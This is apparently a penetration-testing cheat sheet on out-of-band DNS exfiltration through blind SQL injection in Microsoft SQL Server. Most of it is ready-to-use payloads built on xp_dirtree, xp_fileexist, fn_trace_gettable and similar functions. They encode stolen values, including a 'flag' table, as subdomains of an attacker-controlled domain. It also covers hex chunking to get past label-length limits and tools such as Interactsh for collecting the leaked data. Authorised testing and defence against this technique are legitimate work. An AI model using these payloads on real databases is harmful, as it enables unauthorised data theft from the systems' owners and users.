# Out-of-Band (OOB) DNS Exfiltration

## 1. Concept

Coerce the target to send a DNS request to a domain you control, with the stolen data encoded as a subdomain, then read it from the DNS logs. For example 736563726574.YOUR.DOMAIN carries the hex-encoded value "secret".

OOB is worth testing in every methodology. It is faster and more reliable than time-based, and it catches blind injections that produce no delay and no boolean signal (for example a synchronous query with no visible output).

---

## 2. MSSQL Techniques

Each needs different privileges. SELECT 1234 is a placeholder for the data to exfiltrate, YOUR.DOMAIN is your controlled domain.

```sql
-- xp_dirtree
DECLARE @T varchar(1024);SELECT @T=(SELECT 1234);EXEC('master..xp_dirtree "\\'+@T+'.YOUR.DOMAIN\\x"');

-- xp_fileexist
DECLARE @T VARCHAR(1024);SELECT @T=(SELECT 1234);EXEC('master..xp_fileexist "\\'+@T+'.YOUR.DOMAIN\\x"');

-- xp_subdirs
DECLARE @T VARCHAR(1024);SELECT @T=(SELECT 1234);EXEC('master..xp_subdirs "\\'+@T+'.YOUR.DOMAIN\\x"');

-- sys.dm_os_file_exists
DECLARE @T VARCHAR(1024);SELECT @T=(SELECT 1234);SELECT * FROM sys.dm_os_file_exists('\\'+@T+'.YOUR.DOMAIN\x');

-- fn_trace_gettable
DECLARE @T VARCHAR(1024);SELECT @T=(SELECT 1234);SELECT * FROM fn_trace_gettable('\\'+@T+'.YOUR.DOMAIN\x.trc',DEFAULT);

-- fn_get_audit_file
DECLARE @T VARCHAR(1024);SELECT @T=(SELECT 1234);SELECT * FROM fn_get_audit_file('\\'+@T+'.YOUR.DOMAIN\',DEFAULT,DEFAULT);
```

Build the data into a VARCHAR first. This guarantees a string (non-strings can break the query) and lets you split it across sub-domains.

---

## 3. Limitations

Domain labels are limited to 63 characters, the full name to 253 characters, and only letters and digits are safe. Split long values across multiple requests and hex or base64 encode the data.

Split the value into two 63-character chunks (@A, @B) and hex-encode with CONVERT(..., 1).

```sql
DECLARE @T VARCHAR(MAX); DECLARE @A VARCHAR(63); DECLARE @B VARCHAR(63);
SELECT @T=CONVERT(VARCHAR(MAX), CONVERT(VARBINARY(MAX), flag), 1) FROM flag;
SELECT @A=SUBSTRING(@T,3,63);          -- skip the leading 0x
SELECT @B=SUBSTRING(@T,3+63,63);
SELECT * FROM fn_trace_gettable('\\'+@A+'.'+@B+'.YOUR.DOMAIN\x.trc',DEFAULT);
```

When the value is short, @B is empty and the hostname becomes <hex>..YOUR.DOMAIN. The empty label is invalid and no DNS request is sent, so nothing appears in the logs. Guard it:

```sql
'\\'+@A+CASE WHEN @B='' THEN '' ELSE '.'+@B END+'.YOUR.DOMAIN\x.trc'
```

---

## 4. Catching the Data

Use a controlled DNS server, or a tool such as Interactsh or Burp Collaborator to capture OOB interactions without owning a domain.
